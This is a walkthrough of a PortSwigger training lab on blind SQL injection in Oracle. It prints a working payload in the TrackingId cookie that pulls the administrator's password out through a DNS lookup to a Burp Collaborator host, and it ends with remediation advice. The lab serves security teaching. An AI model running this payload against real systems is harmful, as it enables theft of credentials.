# Lab: Blind SQL Injection with Out-of-Band Data Exfiltration

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [Blind SQL injection with out-of-band data exfiltration](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration)

## Overview

The `TrackingId` cookie is vulnerable to blind SQL injection on an Oracle database. The administrator's password is exfiltrated by embedding it in a DNS lookup to Burp Collaborator — the password appears as a subdomain in the DNS query received by Collaborator.

## Key Concepts

- **OOB data exfiltration:** SQL query results are embedded in an external DNS request. The attacker reads the data from the Collaborator DNS log rather than the HTTP response.
- **Oracle DNS exfiltration:** `UTL_HTTP.request('http://'||(SELECT ...)||'.collaborator/')` or via the XML entity trick with the password in the subdomain.
- **Data in DNS subdomain:** The password value is prepended to the Collaborator domain, appearing in the DNS query hostname.

## Attack Flow

### Step 1 — Generate a Collaborator payload

In Burp Suite Professional: **Burp** → **Burp Collaborator client** → **Copy to clipboard**.

### Step 2 — Inject to exfiltrate the password via DNS

Append to `TrackingId`:
```
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual--
```

### Step 3 — Read the password from Collaborator

Poll Burp Collaborator — the DNS query hostname will be `<password>.COLLABORATOR-SUBDOMAIN`. Extract the password subdomain.

### Step 4 — Log in as administrator

Use the extracted password at `/login` — lab solved.

## Note

This lab requires Burp Suite Professional with Burp Collaborator. It cannot be fully automated without access to the Collaborator API.

## Remediation

- Use parameterised queries.
- Restrict outbound network access from the database server.
- Disable Oracle's `UTL_HTTP` and XML external entity features if not needed.
